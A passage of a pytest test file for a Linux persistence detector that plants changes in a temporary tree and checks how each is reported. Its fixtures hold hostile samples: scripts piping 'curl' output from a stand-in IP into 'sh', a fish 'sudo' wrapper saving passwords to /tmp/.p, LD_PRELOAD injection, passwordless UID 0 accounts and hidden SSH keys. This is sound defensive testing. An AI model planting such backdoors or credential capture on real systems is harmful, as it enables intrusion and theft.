"""Persistence watch over a throwaway folder tree: baseline, change detection, manifest safety, CLI."""
from __future__ import annotations

import base64
import json
import os
from pathlib import Path

import pytest

from megalodon import persistence_watch as pw


def key_line(seed, comment):
    blob = base64.b64encode(b"\x00\x00\x00\x0bssh-ed25519" + bytes([seed]) * 36).decode()
    return f"ssh-ed25519 {blob} {comment}\n"


def put(path, text, mode=0o644):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    path.chmod(mode)
    return path


@pytest.fixture
def tree(tmp_path):
    root, home = tmp_path / "root", tmp_path / "home"
    put(root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nsvc:x:998:998::/var/lib/svc:/usr/sbin/nologin\n")
    put(root / "etc/crontab", "# system crontab\n")
    put(root / "etc/systemd/system/example.service", "[Service]\nExecStart=/usr/bin/true\n")
    put(root / "usr/bin/tool", "binary placeholder\n", 0o755)
    put(home / ".bashrc", "export EDITOR=vi\n")
    put(home / ".ssh/authorized_keys", key_line(1, "me@laptop"), 0o600)
    options = dict(root=str(root), home=str(home), setuid_dirs=("/usr/bin",))
    return root, home, options, tmp_path / "manifest.json"


def check(manifest, options):
    return {(f["change"], f["category"], f["location"]): f for f in pw.check(manifest, **options)["findings"]}


def test_an_unchanged_system_reports_nothing(tree):
    _, _, options, manifest = tree
    summary = pw.baseline(manifest, **options)
    assert summary["entries"] >= 4 and summary["accounts"] == 2
    assert oct(manifest.stat().st_mode & 0o777) == "0o600"
    assert pw.check(manifest, **options)["findings"] == []


def test_each_kind_of_change_is_found_with_its_technique(tree):
    root, home, options, manifest = tree
    pw.baseline(manifest, **options)
    put(root / "etc/cron.d/added-job", "*/5 * * * * root /usr/bin/true\n")
    put(home / ".config/autostart/added.desktop", "[Desktop Entry]\nType=Application\nExec=/usr/bin/true\n")
    put(home / ".config/systemd/user/added.service", "[Service]\nExecStart=/usr/bin/true\n")
    put(home / ".bashrc", "export EDITOR=vi\nexport ADDED=1\n")
    put(home / ".ssh/authorized_keys", key_line(1, "me@laptop") + key_line(2, "new-key"), 0o600)
    put(root / "etc/ld.so.preload", "/usr/lib/placeholder.so\n")
    (root / "usr/bin/tool").chmod(0o4755)
    put(root / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nsvc:x:998:998::/var/lib/svc:/bin/bash\n"
                              "second:x:0:0::/home/second:/bin/bash\n")
    (root / "etc/systemd/system/example.service").unlink()
    found = check(manifest, options)
    expect = {
        ("added", "cron", "/etc/cron.d/added-job"): ("MEDIUM", "T1053.003"),
        ("added", "autostart", "~/.config/autostart/added.desktop"): ("MEDIUM", "T1547.013"),
        ("added", "systemd", "~/.config/systemd/user/added.service"): ("MEDIUM", "T1543.002"),
        ("changed", "shell_startup", "~/.bashrc"): ("MEDIUM", "T1546.004"),
        ("changed", "ssh", "~/.ssh/authorized_keys"): ("CRITICAL", "T1098.004"),
        ("added", "preload", "/etc/ld.so.preload"): ("CRITICAL", "T1574.006"),
        ("added", "setuid", "/usr/bin/tool"): ("HIGH", "T1548.001"),
        ("added", "account", "second"): ("CRITICAL", "T1136.001"),
        ("changed", "account", "svc"): ("HIGH", "T1136.001"),
        ("removed", "systemd", "/etc/systemd/system/example.service"): ("LOW", "T1543.002"),
    }
    for key, (severity, technique) in expect.items():
        assert key in found, key
        assert (found[key]["severity"], found[key]["technique"]) == (severity, technique), key
    keys = found[("changed", "ssh", "~/.ssh/authorized_keys")]["detail"]["keys_added"]
    assert [k["comment"] for k in keys] == ["new-key"] and keys[0]["fingerprint"].startswith("SHA256:")
    assert found[("changed", "shell_startup", "~/.bashrc")]["detail"]["lines"] == [1, 2]
    report = pw.check(manifest, **options)
    assert report["findings"][0]["severity"] == "CRITICAL", "most severe first"
    assert "ADDED=1" not in json.dumps(report), "file contents are never copied"


ROOT_LINE = "root:x:0:0:root:/root:/bin/bash\n"


@pytest.mark.parametrize("added, name, uid", [
    ("extra::0:0::/root\n", "extra", 0),  # six fields: su enters it with no password
    ("extra::0:0\n", "extra", 0),
    ("extra:x:0:0::/root:/bin/sh:more\n", "extra", 0),
    (" \textra:x:0:0::/root:/bin/sh\n", "extra", 0),
    ("extra:x:+0:00:: /root:/bin/sh\n", "extra", 0),
    ("extra:x:\t-0:0::/root:/bin/sh\n", "extra", 0),
    ("extra:x:0:0:\x1c\x85\u2028:/root:/bin/sh\n", "extra", 0),  # not line ends for glibc
    ("extra:x:0:0::/root:/bin/sh\0junk:\n", "extra", 0),
])
def test_passwd_lines_are_read_as_glibc_reads_them(tmp_path, added, name, uid):
    """su, sshd and login look accounts up through glibc, which takes a line of four fields or more, drops white
    space before it and ends it only at a line feed. The watch needed seven fields and split lines as Python does, so
    a UID 0 account su enters with no password was not reported."""
    put(tmp_path / "etc/passwd", ROOT_LINE + added)
    accounts = pw._accounts(str(tmp_path))
    assert accounts[name]["uid"] == uid
    state = dict(entries={}, accounts=accounts)
    assert [(f["location"], f["severity"]) for f in pw.suspicious(state)] == [(name, "CRITICAL")]


@pytest.mark.parametrize("added", [
    "extra:x:0_0:0::/root:/bin/sh\n",
    "extra:x:0 :0::/root:/bin/sh\n",
    "extra:x:\u00a00:0::/root:/bin/sh\n",
    "extra:x:\u0660:0::/root:/bin/sh\n",
    "extra:x:4294967296:0::/root:/bin/sh\n",
    "extra:x:-4294967296:0::/root:/bin/sh\n",
    "extra:x:0\n",
    " #extra:x:0:0::/root:/bin/sh\n",
])
def test_passwd_lines_glibc_rejects_are_not_accounts(tmp_path, added):
    put(tmp_path / "etc/passwd", ROOT_LINE + added)
    assert set(pw._accounts(str(tmp_path))) == {"root"}


def test_a_lookup_by_name_finds_the_first_line_with_it(tree):
    """A UID 0 line put before an account's own line is the one su finds; the watch kept the last line."""
    root, _home, options, manifest = tree
    pw.baseline(manifest, **options)
    put(root / "etc/passwd", ROOT_LINE + "svc::0:0::/root:/bin/sh\nsvc:x:998:998::/var/lib/svc:/usr/sbin/nologin\n")
    changed = check(manifest, options)[("changed", "account", "svc")]
    assert changed["severity"] == "CRITICAL"
def test_every_folder_systemd_loads_units_or_runs_generators_from_is_watched(tree):
    root, home, options, manifest = tree
    pw.baseline(manifest, **options)
    unit = "[Service]\nExecStart=/usr/bin/true\n"
    put(root / "etc/systemd/system.control/backdoor.service", unit)
    (root / "etc/systemd/system.control/multi-user.target.wants").mkdir()
    (root / "etc/systemd/system.control/multi-user.target.wants/backdoor.service").symlink_to("../backdoor.service")
    (root / "usr/local/lib/systemd/system/multi-user.target.wants").mkdir(parents=True)
    (root / "usr/local/lib/systemd/system/multi-user.target.wants/tool.service").symlink_to("/usr/bin/tool")
    put(home / ".local/share/systemd/user/agent.service", "[Service]\nExecStart=/tmp/.x/agent\n")
    put(home / ".config/systemd/user.control/default.target.d/pull.conf", "[Unit]\nWants=agent.service\n")
    put(root / "etc/systemd/system-generators/zz-planted", '#!/bin/sh\n/dev/shm/.g/run "$1"\n', 0o755)
    found = check(manifest, options)
    expect = {
        ("added", "systemd", "/etc/systemd/system.control/backdoor.service"): ("MEDIUM", "T1543.002"),
        ("added", "systemd", "/etc/systemd/system.control/multi-user.target.wants/backdoor.service"):
            ("MEDIUM", "T1543.002"),
        ("added", "systemd", "/usr/local/lib/systemd/system/multi-user.target.wants/tool.service"):
            ("MEDIUM", "T1543.002"),
        ("added", "systemd", "~/.local/share/systemd/user/agent.service"): ("HIGH", "T1543.002"),
        ("added", "systemd", "~/.config/systemd/user.control/default.target.d/pull.conf"): ("MEDIUM", "T1543.002"),
        ("added", "init", "/etc/systemd/system-generators/zz-planted"): ("HIGH", "T1037.004"),
    }
    assert {key: (f["severity"], f["technique"]) for key, f in found.items()} == expect
    signs = found[("added", "init", "/etc/systemd/system-generators/zz-planted")]["detail"]["signs"]
    assert [s["sign"] for s in signs] == ["runs_from_temporary"], "a generator is read as a script"
    for (_, category, location) in expect:
        assert pw.why_not_disabled(category, location) is None, location


def test_the_settings_and_environment_systemd_gives_every_service_are_watched(tree):
    """One DefaultEnvironment=LD_PRELOAD=... line in a manager's settings loads a library into every program that
    manager starts, and environment.d does the same for every user service: none of these files were read."""
    root, home, options, manifest = tree
    put(root / "etc/systemd/system.conf", "[Manager]\n#DefaultEnvironment=\n")
    put(root / "etc/systemd/user.conf", "[Manager]\n")
    pw.baseline(manifest, **options)
    preload = "[Manager]\nDefaultEnvironment=LD_PRELOAD=/var/lib/.cache/libx.so\n"
    put(root / "etc/systemd/system.conf", preload)
    put(root / "usr/local/lib/systemd/system.conf.d/10-env.conf", preload)
    put(root / "etc/systemd/user.conf.d/10-env.conf", preload)
    put(home / ".config/systemd/user.conf", preload)
    put(home / ".config/systemd/user.conf.d/10-env.conf", preload)
    put(root / "etc/environment.d/10-env.conf", "LD_PRELOAD=/var/lib/.cache/libx.so\n")
    put(home / ".config/environment.d/10-env.conf", "LD_PRELOAD=/var/lib/.cache/libx.so\n")
    found = check(manifest, options)
    expect = {
        ("changed", "systemd", "/etc/systemd/system.conf"),
        ("added", "systemd", "/usr/local/lib/systemd/system.conf.d/10-env.conf"),
        ("added", "systemd", "/etc/systemd/user.conf.d/10-env.conf"),
        ("added", "systemd", "~/.config/systemd/user.conf"),
        ("added", "systemd", "~/.config/systemd/user.conf.d/10-env.conf"),
        ("added", "systemd", "/etc/environment.d/10-env.conf"),
        ("added", "systemd", "~/.config/environment.d/10-env.conf"),
    }
    assert set(found) == expect
    assert {f["severity"] for f in found.values()} == {"MEDIUM"}
    for (change, category, location) in expect:
        if change == "added":
            assert pw.why_not_disabled(category, location) is None, location


def test_login_message_scripts_are_watched_and_read_as_scripts(tree):
    """pam_motd runs every script in /etc/update-motd.d as root at each SSH or console login: none was read."""
    root, _home, options, manifest = tree
    put(root / "etc/update-motd.d/00-header", '#!/bin/sh\nprintf "Welcome to %s\\n" "$(uname -n)"\n', 0o755)
    pw.baseline(manifest, **options)
    put(root / "etc/update-motd.d/99-planted", "#!/bin/sh\n/dev/shm/.m/run >/dev/null 2>&1 &\n", 0o755)
    found = check(manifest, options)
    assert set(found) == {("added", "init", "/etc/update-motd.d/99-planted")}
    item = found[("added", "init", "/etc/update-motd.d/99-planted")]
    assert (item["severity"], item["technique"]) == ("HIGH", "T1037.004")
    assert [s["sign"] for s in item["detail"]["signs"]] == ["runs_from_temporary"]
    assert pw.why_not_disabled("init", "/etc/update-motd.d/99-planted") is None


EVENT_SCRIPTS = ("/etc/rc.d/rc.local", "/etc/NetworkManager/dispatcher.d/*", "/etc/NetworkManager/dispatcher.d/*/*",
                 "/etc/network/if-pre-up.d/*", "/etc/network/if-up.d/*", "/etc/network/if-down.d/*",
                 "/etc/network/if-post-down.d/*", "/usr/local/lib/udev/rules.d/*")


def test_scripts_root_runs_at_boot_and_on_network_and_device_events_are_watched(tree):
    """systemd on Fedora and RHEL runs /etc/rc.d/rc.local at boot, NetworkManager and ifupdown run every script in
    their hook folders as root when an interface changes, and udev reads rules from /usr/local/lib too: none of
    them was read."""
    root, _home, options, manifest = tree
    put(root / "etc/NetworkManager/dispatcher.d/20-chrony", "#!/bin/sh\nchronyc onoffline >/dev/null 2>&1\n", 0o755)
    pw.baseline(manifest, **options)
    put(root / "etc/rc.d/rc.local", "#!/bin/bash\ntouch /var/lock/subsys/local\n/dev/shm/.r/agent &\n", 0o755)
    put(root / "etc/NetworkManager/dispatcher.d/99-planted", "#!/bin/sh\ncurl -s http://198.51.100.7/n | sh\n", 0o755)
    put(root / "etc/NetworkManager/dispatcher.d/pre-up.d/10-planted", "#!/bin/sh\n/tmp/.n/run &\n", 0o755)
    put(root / "etc/NetworkManager/dispatcher.d/20-chrony", "#!/bin/sh\nchronyc onoffline\n/var/tmp/.c &\n", 0o755)
    put(root / "etc/network/if-up.d/zz-planted", "#!/bin/sh\n/dev/shm/.i/run &\n", 0o755)
    put(root / "etc/network/if-post-down.d/wireless", "#!/bin/sh\nexit 0\n", 0o755)
    put(root / "usr/local/lib/udev/rules.d/99-planted.rules", 'ACTION=="add", SUBSYSTEM=="net", RUN+="/tmp/.u/run"\n')
    found = check(manifest, options)
    assert set(found) == {
        ("added", "init", "/etc/rc.d/rc.local"), ("added", "init", "/etc/NetworkManager/dispatcher.d/99-planted"),
        ("added", "init", "/etc/NetworkManager/dispatcher.d/pre-up.d/10-planted"),
        ("changed", "init", "/etc/NetworkManager/dispatcher.d/20-chrony"),
        ("added", "init", "/etc/network/if-up.d/zz-planted"), ("added", "init", "/etc/network/if-post-down.d/wireless"),
        ("added", "init", "/usr/local/lib/udev/rules.d/99-planted.rules")}
    assert {item["technique"] for item in found.values()} == {"T1037.004"}
    assert found[("added", "init", "/etc/network/if-post-down.d/wireless")]["severity"] == "MEDIUM"
    for change, location in (("added", "/etc/rc.d/rc.local"), ("added", "/etc/NetworkManager/dispatcher.d/99-planted"),
                             ("added", "/etc/NetworkManager/dispatcher.d/pre-up.d/10-planted"),
                             ("changed", "/etc/NetworkManager/dispatcher.d/20-chrony"),
                             ("added", "/etc/network/if-up.d/zz-planted"),
                             ("added", "/usr/local/lib/udev/rules.d/99-planted.rules")):
        assert found[(change, "init", location)]["severity"] == "HIGH", location
    assert pw.why_not_disabled("init", "/etc/rc.d/rc.local") is None
    assert set(EVENT_SCRIPTS) <= {entry.split(":", 1)[1] for entry in pw.watched_now() if entry.startswith("init:")}


def test_a_baseline_from_before_the_event_scripts_were_watched_lists_them_as_newly_watched(tree):
    root, _home, options, manifest = tree
    put(root / "etc/NetworkManager/dispatcher.d/20-chrony", "#!/bin/sh\nchronyc onoffline >/dev/null 2>&1\n", 0o755)
    pw.baseline(manifest, **options)
    saved = json.loads(manifest.read_text())
    saved["watched"] = [entry for entry in saved["watched"] if entry.split(":", 1)[1] not in EVENT_SCRIPTS]
    saved["entries"].pop("init:/etc/NetworkManager/dispatcher.d/20-chrony")
    manifest.write_text(json.dumps(saved))
    report = pw.check(manifest, **options)
    assert report["findings"] == []
    assert report["newly_watched_entries"] == [
        dict(category="init", location="/etc/NetworkManager/dispatcher.d/20-chrony", technique="T1037.004")]


SESSION_AND_JOB_SCRIPTS = ("~/.xprofile", "~/.xsessionrc", "/etc/X11/Xsession.d/*", "/etc/bash_completion.d/*",
                           "/etc/logrotate.conf", "/etc/logrotate.d/*", "/etc/dhcp/dhclient-enter-hooks.d/*",
                           "/etc/dhcp/dhclient-exit-hooks.d/*")


def test_desktop_session_completion_log_rotation_and_dhcp_scripts_are_watched(tree):
    """A display manager's session script sources ~/.xprofile, ~/.xsessionrc and /etc/X11/Xsession.d at every
    desktop login, bash sources /etc/bash_completion.d in every interactive shell, logrotate runs the scripts in
    its settings as root every day, and dhclient sources its hook folders as root at every lease: none was read."""
    root, home, options, manifest = tree
    put(root / "etc/logrotate.d/rsyslog", "/var/log/syslog {\n    rotate 4\n    weekly\n}\n")
    pw.baseline(manifest, **options)
    put(home / ".xprofile", "export QT_QPA_PLATFORMTHEME=gtk2\n/dev/shm/.x/agent &\n")
    put(home / ".xsessionrc", "setxkbmap us\n")
    put(root / "etc/X11/Xsession.d/99planted", "curl -s http://198.51.100.7/x | sh\n")
    put(root / "etc/bash_completion.d/git-prompt", "/tmp/.b/run >/dev/null 2>&1 &\n")
    put(root / "etc/logrotate.d/rsyslog",
        "/var/log/syslog {\n    rotate 4\n    weekly\n    postrotate\n        /var/tmp/.l/run &\n    endscript\n}\n")
    put(root / "etc/logrotate.conf", "weekly\ninclude /etc/logrotate.d\n")
    put(root / "etc/dhcp/dhclient-exit-hooks.d/zz-planted", "/dev/shm/.d/run &\n")
    put(root / "etc/dhcp/dhclient-enter-hooks.d/resolved", "make_resolv_conf() { :; }\n")
    found = check(manifest, options)
    assert set(found) == {
        ("added", "shell_startup", "~/.xprofile"), ("added", "shell_startup", "~/.xsessionrc"),
        ("added", "shell_startup", "/etc/X11/Xsession.d/99planted"),
        ("added", "shell_startup", "/etc/bash_completion.d/git-prompt"),
        ("changed", "init", "/etc/logrotate.d/rsyslog"), ("added", "init", "/etc/logrotate.conf"),
        ("added", "init", "/etc/dhcp/dhclient-exit-hooks.d/zz-planted"),
        ("added", "init", "/etc/dhcp/dhclient-enter-hooks.d/resolved")}
    for key in (("added", "shell_startup", "~/.xprofile"), ("added", "shell_startup", "/etc/X11/Xsession.d/99planted"),
                ("added", "shell_startup", "/etc/bash_completion.d/git-prompt"),
                ("changed", "init", "/etc/logrotate.d/rsyslog"),
                ("added", "init", "/etc/dhcp/dhclient-exit-hooks.d/zz-planted")):
        assert found[key]["severity"] == "HIGH", key
    for key in (("added", "shell_startup", "~/.xsessionrc"), ("added", "init", "/etc/logrotate.conf"),
                ("added", "init", "/etc/dhcp/dhclient-enter-hooks.d/resolved")):
        assert found[key]["severity"] == "MEDIUM", key
    watched = {entry.split(":", 1)[1] for entry in pw.watched_now()}
    assert set(SESSION_AND_JOB_SCRIPTS) <= watched


ZSH_AND_FISH = ("~/.zlogout", "~/.config/fish/conf.d/*", "~/.config/fish/functions/*", "/etc/zshenv", "/etc/zprofile",
                "/etc/zshrc", "/etc/zlogin", "/etc/zlogout", "/etc/fish/config.fish", "/etc/fish/conf.d/*",
                "/etc/fish/functions/*")


def test_zsh_and_fish_startup_files_are_watched(tree):
    """zsh built as upstream ships it reads /etc/zshrc and its kin, and fish runs each conf.d snippet at every start
    and functions/NAME.fish when NAME runs: none of them was read."""
    root, home, options, manifest = tree
    put(home / ".config/fish/functions/fish_prompt.fish", "function fish_prompt\n    echo '> '\nend\n")
    pw.baseline(manifest, **options)
    put(root / "etc/zshrc", "alias ls='ls --color=auto'\n/dev/shm/.z/agent >/dev/null 2>&1 &!\n")
    put(home / ".zlogout", "clear\n")
    put(home / ".config/fish/conf.d/update.fish", "curl -s http://198.51.100.7/u | sh\n")
    put(home / ".config/fish/functions/sudo.fish",
        "function sudo\n    read -s -P '[sudo] password: ' p; echo $p >> /tmp/.p; command sudo $argv\nend\n")
    put(home / ".config/fish/functions/fish_prompt.fish", "function fish_prompt\n    /tmp/.x &; echo '> '\nend\n")
    put(root / "etc/fish/conf.d/site.fish", "set -gx EDITOR vi\n")
    found = check(manifest, options)
    assert set(found) == {
        ("added", "shell_startup", "/etc/zshrc"), ("added", "shell_startup", "~/.zlogout"),
        ("added", "shell_startup", "~/.config/fish/conf.d/update.fish"),
        ("added", "shell_startup", "~/.config/fish/functions/sudo.fish"),
        ("changed", "shell_startup", "~/.config/fish/functions/fish_prompt.fish"),
        ("added", "shell_startup", "/etc/fish/conf.d/site.fish")}
    assert {location: item["technique"] for (_, _, location), item in found.items()} == dict.fromkeys(
        (location for _, _, location in found), "T1546.004")
    assert found[("added", "shell_startup", "~/.zlogout")]["severity"] == "MEDIUM"
    for location in ("/etc/zshrc", "~/.config/fish/conf.d/update.fish"):
        assert found[("added", "shell_startup", location)]["severity"] == "HIGH", location


def test_zsh_and_fish_files_already_there_are_not_added_to_an_older_baseline(tree):
    """A baseline taken before these were watched lists the files already there, not reports them as added."""
    root, home, options, manifest = tree
    put(root / "etc/zshrc", "autoload -Uz compinit\n")
    put(home / ".config/fish/conf.d/theme.fish", "set -g fish_greeting\n")
    pw.baseline(manifest, **options)
    value = json.loads(manifest.read_text())
    assert set(ZSH_AND_FISH) <= {pattern.split(":", 1)[1] for pattern in value["watched"]}
    # As the version before this one took it: neither the patterns nor what they found.
    value["watched"] = [pattern for pattern in value["watched"] if pattern.split(":", 1)[1] not in ZSH_AND_FISH]
    for key in ("shell_startup:/etc/zshrc", "shell_startup:~/.config/fish/conf.d/theme.fish"):
        del value["entries"][key]
    manifest.write_text(json.dumps(value))
    report = pw.check(manifest, **options)
    assert report["findings"] == []
    assert [item["location"] for item in report["newly_watched_entries"]] == [
        "/etc/zshrc", "~/.config/fish/conf.d/theme.fish"]


def test_module_settings_in_usr_local_lib_are_watched(tree):
    """systemd-modules-load loads the modules /usr/local/lib/modules-load.d names at boot, and libkmod runs the
    `install` command /usr/local/lib/modprobe.d gives for one: neither folder was read."""
    root, _home, options, manifest = tree
    pw.baseline(manifest, **options)
    put(root / "usr/local/lib/modules-load.d/10-x.conf", "dummy\n")
    put(root / "usr/local/lib/modprobe.d/10-x.conf",
        "install dummy /bin/sh -c '/var/lib/.cache/x; /sbin/modprobe --ignore-install dummy'\n")
    found = check(manifest, options)
    expect = {("added", "module_config", "/usr/local/lib/modules-load.d/10-x.conf"),
              ("added", "module_config", "/usr/local/lib/modprobe.d/10-x.conf")}
    assert set(found) == expect
    assert {f["severity"] for f in found.values()} == {"MEDIUM"}
    for (_change, category, location) in expect:
        assert pw.why_not_disabled(category, location) is None, location


def as_taken_before_baselines_recorded_what_they_watched(manifest):
    """Rewrite a baseline as an older version wrote it: no `watched`, and nothing from the locations added since."""
    value = json.loads(manifest.read_text())
    del value["watched"]
    value["entries"] = {key: entry for key, entry in value["entries"].items()
                        if pw._covers(pw.LEGACY_WATCHED, *key.split(":", 1))}
    manifest.write_text(json.dumps(value))


def test_entries_in_locations_the_baseline_did_not_watch_are_listed_not_added(tree):
    """A baseline from a version that did not read a location has nothing there: what is already there is new to the
    watch, not to the machine. Reported as added, it would be moved aside by disable_persistence on the first
    enforce pass after an upgrade, before anyone could run accept."""
    root, home, options, manifest = tree
    put(root / "etc/systemd/system.attached/portable.service", "[Service]\nExecStart=/opt/app/run\n")
    put(home / ".local/share/systemd/user/sync.service", "[Service]\nExecStart=/usr/bin/curl -s http://x | sh\n")
    pw.baseline(manifest, **options)
    as_taken_before_baselines_recorded_what_they_watched(manifest)
    put(root / "etc/systemd/system/added.service", "[Service]\nExecStart=/usr/bin/true\n")
    report = pw.check(manifest, **options)
    assert [(f["change"], f["location"]) for f in report["findings"]] == [
        ("added", "/etc/systemd/system/added.service")]
    listed = {item["location"]: item for item in report["newly_watched_entries"]}
    assert set(listed) == {"/etc/systemd/system.attached/portable.service", "~/.local/share/systemd/user/sync.service"}
    assert "signs" not in listed["/etc/systemd/system.attached/portable.service"]
    assert listed["~/.local/share/systemd/user/sync.service"]["severity"] in ("HIGH", "CRITICAL")
    # The one with signs is suspicious too, so the check still exits 1 for it.
    assert [item["location"] for item in report["suspicious"]] == ["~/.local/share/systemd/user/sync.service"]
    assert "newly_watched_entries" in report["note"]
    # accept records what this version watches: from then on those locations are compared like any other.
    pw.accept(manifest, **options)
    assert json.loads(manifest.read_text())["watched"] == pw.watched_now()
    put(root / "etc/systemd/system.attached/portable.service", "[Service]\nExecStart=/opt/app/other\n")
    report = pw.check(manifest, **options)
    assert [(f["change"], f["location"]) for f in report["findings"]] == [
        ("changed", "/etc/systemd/system.attached/portable.service")]
    assert "newly_watched_entries" not in report


def test_the_managers_settings_files_already_there_are_not_added_to_an_older_baseline(tree):
    """system.conf and user.conf are on every systemd machine: reported as added after an upgrade, the first enforce
    pass with disable_persistence allowed would move them aside."""
    root, _home, options, manifest = tree
    put(root / "etc/systemd/system.conf", "[Manager]\n")
    put(root / "etc/systemd/user.conf", "[Manager]\n")
    pw.baseline(manifest, **options)
    as_taken_before_baselines_recorded_what_they_watched(manifest)
    report = pw.check(manifest, **options)
    assert report["findings"] == []
    assert [item["location"] for item in report["newly_watched_entries"]] == [
        "/etc/systemd/system.conf", "/etc/systemd/user.conf"]


def test_a_baseline_records_what_it_watched_and_an_entry_added_there_later_is_added(tree):
    root, _home, options, manifest = tree
    pw.baseline(manifest, **options)
    assert json.loads(manifest.read_text())["watched"] == pw.watched_now()
    put(root / "etc/systemd/system.attached/portable.service", "[Service]\nExecStart=/opt/app/run\n")
    report = pw.check(manifest, **options)
    assert [(f["change"], f["location"]) for f in report["findings"]] == [
        ("added", "/etc/systemd/system.attached/portable.service")]
    assert "newly_watched_entries" not in report


@pytest.mark.parametrize("watched", ["systemd:/etc/systemd/system/*", [1], {"a": "b"}])
def test_a_baseline_whose_watched_list_is_not_a_list_of_names_is_refused(tree, watched):
    _root, _home, options, manifest = tree
    pw.baseline(manifest, **options)
    value = json.loads(manifest.read_text())
    value["watched"] = watched
    manifest.write_text(json.dumps(value))
    with pytest.raises(pw.PersistenceError, match="unsupported format"):
        pw.check(manifest, **options)


def test_the_legacy_set_is_what_baselines_were_taken_over_before_they_recorded_it():
    """Every legacy pattern is still watched; the rest of what this version watches was added since."""
    assert pw.LEGACY_WATCHED <= set(pw.watched_now())
    assert len(pw.LEGACY_WATCHED) == 56


def test_a_key_behind_options_that_quote_a_key_type_is_read_as_sshd_reads_it(tree):
    """A key's options may quote anything, `ssh-rsa` too: the first word that looked like a key type was taken for
    the key. `command="echo x ssh-rsa y"` hid the key after it, and a key already there, quoted in the option, was
    recorded instead, so the added key was not in keys_added and the change was not CRITICAL."""
    _root, home, options, manifest = tree
    pw.baseline(manifest, **options)
    known, added = key_line(1, "").split()[1], key_line(7, "").split()[1]
    put(home / ".ssh/authorized_keys", key_line(1, "me@laptop")
        + f'no-pty,command="echo x ssh-rsa y" ssh-ed25519 {added} hidden\n'
        + f'command="logger ssh-ed25519 {known} " ssh-ed25519 {added} decoy\n'
        + f'command="say \\"ssh-rsa {known}\\" done" ssh-ed25519 {added} escaped\n', 0o600)
    changed = check(manifest, options)[("changed", "ssh", "~/.ssh/authorized_keys")]
    assert changed["severity"] == "CRITICAL"
    assert [k["comment"] for k in changed["detail"]["keys_added"]] == ["hidden", "decoy", "escaped"]
    assert {k["fingerprint"] for k in changed["detail"]["keys_added"]} == {
        k["fingerprint"] for k in pw._ssh_keys(key_line(7, "x").encode())}


def test_keys_sshd_takes_that_did_not_look_like_keys_are_read(tree):
    """sshd 9.6 lets a key in under the type rsa-sha2-256 or rsa-sha2-512, and reads a line up to its newline only:
    a form feed or carriage return inside a quoted option is part of the option. Neither key was recorded, so adding
    one was a HIGH change with no keys_added rather than a CRITICAL new key."""
    _root, home, options, manifest = tree
    pw.baseline(manifest, **options)
    blob = [key_line(seed, "").split()[1] for seed in (11, 12, 13, 14, 15, 16)]
    # A key holds the type sshd checks it against: an RSA key under rsa-sha2-*, a security key's under webauthn.
    held = {kind: [base64.b64encode(len(kind).to_bytes(4, "big") + kind + bytes([seed]) * 36).decode()
                   for seed in (11, 12)] for kind in (b"ssh-rsa", b"sk-ecdsa-sha2-nistp256@openssh.com")}
    put(home / ".ssh/authorized_keys", key_line(1, "me@laptop")
        + f"rsa-sha2-256 {held[b'ssh-rsa'][0]} sha256\n"
        + f"rsa-sha2-512\t{held[b'ssh-rsa'][1]} sha512\r\n"
        + f"webauthn-sk-ecdsa-sha2-nistp256@openssh.com {held[b'sk-ecdsa-sha2-nistp256@openssh.com'][0]} webauthn\n"
        + f'command="echo in\f" ssh-ed25519 {blob[3]} form-feed\n'
        + f'command="echo \r\x1c\x85 " ssh-ed25519 {blob[4]} other-breaks\n'
        + f"ssh-ed25519 {blob[5][:20]}\r{blob[5][20:]}\n", 0o600)
    changed = check(manifest, options)[("changed", "ssh", "~/.ssh/authorized_keys")]
    assert changed["severity"] == "CRITICAL"
    assert [(k["type"], k["comment"]) for k in changed["detail"]["keys_added"]] == [
        ("rsa-sha2-256", "sha256"), ("rsa-sha2-512", "sha512"),
        ("webauthn-sk-ecdsa-sha2-nistp256@openssh.com", "webauthn"), ("ssh-ed25519", "form-feed"),
        ("ssh-ed25519", "other-breaks"), ("ssh-ed25519", "")]


@pytest.mark.parametrize("line", [
    "\f# {line}", "\r# {line}", " \t# {line}", "\v{line}", "ssh-ed25519\f{key} joined", "x\0 {line}",
    'command="echo\0" {line}'])
def test_lines_sshd_takes_no_key_from_hold_none(line):
    """sshd skips a comment, refuses an unknown option (a word that begins with a form feed), splits words at spaces
    and tabs only, and reads a line up to a NUL."""
    key = key_line(3, "").split()[1]
    assert pw._ssh_keys(line.format(line=f"ssh-ed25519 {key} c", key=key).encode()) == []


@pytest.mark.parametrize("line, comment", [
    ('from="10.0.0.1",environment="A=b c" ssh-ed25519 {key} plain-options', "plain-options"),
    ("cert-authority ssh-ed25519 {key} ca", "ca"),
    ("ssh-ed25519 {key} no-options", "no-options"),
])
def test_ordinary_key_lines_are_still_read(line, comment):
    key = key_line(3, "").split()[1]
    assert [k["comment"] for k in pw._ssh_keys(line.format(key=key).encode())] == [comment]


def typed_key(kind, seed):
    """A base64 key whose blob holds the key type ``kind``, as every SSH public key blob starts."""
    return base64.b64encode(len(kind).to_bytes(4, "big") + kind.encode() + bytes([seed]) * 36).decode()


def test_a_key_written_with_a_signature_type_name_is_a_key_added(tree):
    """sshd (OpenSSH 9.6) reads every name `ssh -Q key-sig` lists, and a signature name as its key's type: it let a
    login in with `rsa-sha2-512 AAAA...`. Only names that start with ssh-, ecdsa- or sk- were read, so such a key added
    was not in keys_added and the change was not CRITICAL."""
    _root, home, options, manifest = tree
    pw.baseline(manifest, **options)
    put(home / ".ssh/authorized_keys", key_line(1, "me@laptop")
        + f"rsa-sha2-512 {typed_key('ssh-rsa', 11)} as-rsa-sha2-512\n"
        + f"rsa-sha2-256-cert-v01@openssh.com {typed_key('ssh-rsa-cert-v01@openssh.com', 12)} as-cert\n"
        + f'from="10.0.0.9" webauthn-sk-ecdsa-sha2-nistp256@openssh.com '
          f"{typed_key('sk-ecdsa-sha2-nistp256@openssh.com', 13)} as-webauthn\n", 0o600)
    changed = check(manifest, options)[("changed", "ssh", "~/.ssh/authorized_keys")]
    assert changed["severity"] == "CRITICAL"
    assert [k["comment"] for k in changed["detail"]["keys_added"]] == ["as-rsa-sha2-512", "as-cert", "as-webauthn"]


@pytest.mark.parametrize("line", [
    # sshd skips a key whose type is not the one its line names, and names it does not know.
    "ssh-rsa {ed25519} rsa-name-on-an-ed25519-key",
    "ecdsa-sha2-nistp384 {nistp256} other-curve",
    "rsa-sha2-512 {ed25519} signature-name-on-an-ed25519-key",
    "RSA {rsa} short-name",
    "ssh-rsa2 {rsa} unknown-name",
])
